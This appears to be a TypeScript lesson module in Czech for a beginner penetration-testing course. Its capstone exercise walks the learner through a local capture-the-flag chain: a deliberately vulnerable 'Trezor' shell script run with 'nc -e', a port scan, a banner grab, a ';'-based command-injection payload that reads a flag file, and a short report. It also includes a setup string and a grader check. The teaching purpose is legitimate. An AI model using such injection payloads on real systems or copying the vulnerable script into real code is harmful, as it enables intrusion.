import type { Module } from '../types'

/* HERO — Závěrečná zakázka: kompletní test od průzkumu po report. */
const HERO_SETUP =
  `echo "FLAG-0HERO-HERO-ZAKAZKA" > "$HOME/hero_flag.txt"; printf '#!/bin/sh\\nread C\\necho "== Trezor SluzbaY 2.1 =="\\nsh -c "echo zpracovavam: $C"\\n' > "$HOME/trezor.sh"; chmod +x "$HOME/trezor.sh"`

export const heroModule: Module = {
  id: 'hero-m1',
  level: 'hero',
  title: 'Závěrečná zakázka',
  blurb: 'Všechno dohromady: od průzkumu přes průnik až po report. Ukaž, že jsi HERO.',
  lessons: [
    {
      id: 'hero-zakazka',
      level: 'hero',
      moduleId: 'hero-m1',
      title: 'Kompletní test cvičného stroje',
      subtitle: 'HERO · Závěrečná zakázka',
      minutes: 20,
      schema: 'hero-zakazka',
      cards: [
        {
          heading: 'Tvoje první „ostrá" zakázka (cvičná)',
          body: [
            'Máš souhlas otestovat cvičný stroj v garáži. Projdeš celý řetězec, co ses naučil: **průzkum → skenování → enumerace → zneužití → report**. Na konci je vlajka a hlášení.',
            'Na stroji běží „Trezor SluzbaY" na nějakém portu. Je zranitelný stejně jako služby, které jsi už lámal. Tvůj úkol: najdi ho, dostaň se dovnitř, získej vlajku a sepiš nález.',
          ],
        },
        {
          heading: 'Postup',
          body: [
            '**1)** Nastartuj cvičný stroj (službu). **2)** Proskenuj porty a najdi otevřený. **3)** Připoj se a přečti banner (jaká služba). **4)** Zneužij ji (injekce) a získej vlajku. **5)** Zapiš nález do reportu.',
            'Příkazy máš připravené — ale čti, co děláš. Tohle je zkouška z celé cesty.',
          ],
        },
      ],
      why: [
        'Reálný test není jeden trik, ale řetěz: každý krok staví na předchozím. Tahle zakázka tě provede celým postupem tak, jak probíhá doopravdy.',
      ],
      defense: [
        'Všimni si, kolik míst by útok zastavilo: zavřený port, neukecaný banner, ošetřený vstup, nejmenší oprávnění. Bezpečnost je vrstvení — stačí, aby držela jedna vrstva.',
      ],
      exercise: {
        id: 'ex-hero',
        title: 'Zakázka: od průzkumu po vlajku a report',
        brief: [
          'Projdi celý řetězec. Spouštěj příkazy po jednom a sleduj, co ti vrací. Cíl: získat vlajku a mít report.',
        ],
        commands: [
          { cmd: 'nc -lk -p 1337 -e ~/trezor.sh &', note: '1) Nastartuj cvičný stroj (službu).' },
          { cmd: 'for p in 1335 1336 1337 1338; do nc -w 1 127.0.0.1 $p </dev/null >/dev/null 2>&1 && echo "OTEVRENY $p"; done', note: '2) Sken portů — najdi otevřený.' },
          { cmd: `printf 'ahoj\\n' | nc -w 2 127.0.0.1 1337`, note: '3) Enumerace — přečti banner (jaká služba a verze).' },
          { cmd: `printf 'x; cat /home/user/hero_flag.txt\\n' | nc -w 2 127.0.0.1 1337 | tee ~/hero.txt`, note: '4) Zneužití — command injection pro vlajku.' },
          { cmd: `printf 'NALEZ: command injection v SluzbaY, uniik vlajky\\nZAVAZNOST: kriticka\\nNAPRAVA: validovat vstup, neslepovat prikazy\\n' > ~/hero_report.txt`, note: '5) Report nálezu.' },
          { cmd: 'echo "=== VLAJKA ==="; cat ~/hero.txt; echo "=== REPORT ==="; cat ~/hero_report.txt', note: 'Shrnutí zakázky.' },
        ],
        hints: [
          'Jdi po krocích: služba → sken → banner → injekce → report.',
          'Vlajku získáš injekcí přes `;` do „trezoru" na portu 1337 (jako v lekci o command injection).',
          'Pro splnění musíš mít vlajku v ~/hero.txt a report (NALEZ) v ~/hero_report.txt.',
        ],
        setup: HERO_SETUP,
        check: 'grep -q "FLAG-0HERO-HERO-ZAKAZKA" "$HOME/hero.txt" 2>/dev/null && grep -q "NALEZ" "$HOME/hero_report.txt" 2>/dev/null',
        successMessage: 'Dokázal jsi to, Tommy. Kompletní test od průzkumu po report — jsi HERO. 🏆',
      },
      quiz: {
        questions: [
          {
            q: 'Jaké je správné pořadí fází testu?',
            choices: [
              { text: 'Průzkum → sken → enumerace → zneužití → report', correct: true, explain: 'Přesně — každý krok staví na předchozím.' },
              { text: 'Report → zneužití → sken', correct: false, explain: 'Report je až na konci.' },
              { text: 'Rovnou zneužití bez průzkumu', correct: false, explain: 'Bez průzkumu nevíš, co a jak.' },
            ],
          },
          {
            q: 'Co je na bezpečnosti důležité, že „stačí jedna vrstva"?',
            choices: [
              { text: 'Je to vrstvení — útok zastaví kterákoli funkční obrana', correct: true, explain: 'Ano — proto se obrana skládá do vrstev.' },
              { text: 'Stačí jedno heslo na všechno', correct: false, explain: 'Pravý opak.' },
              { text: 'Bezpečnost nejde zařídit', correct: false, explain: 'Jde — vrstvením obran.' },
            ],
          },
        ],
      },
      furtherLinks: [
        { label: 'TryHackMe', url: 'https://tryhackme.com', note: 'pokračuj vedenými místnostmi' },
        { label: 'Hack The Box', url: 'https://www.hackthebox.com', note: 'ostré cvičné stroje' },
        { label: 'OWASP Juice Shop', url: 'https://owasp.org/www-project-juice-shop/', note: 'celý OWASP Top 10 naostro' },
      ],
    },
  ],
}
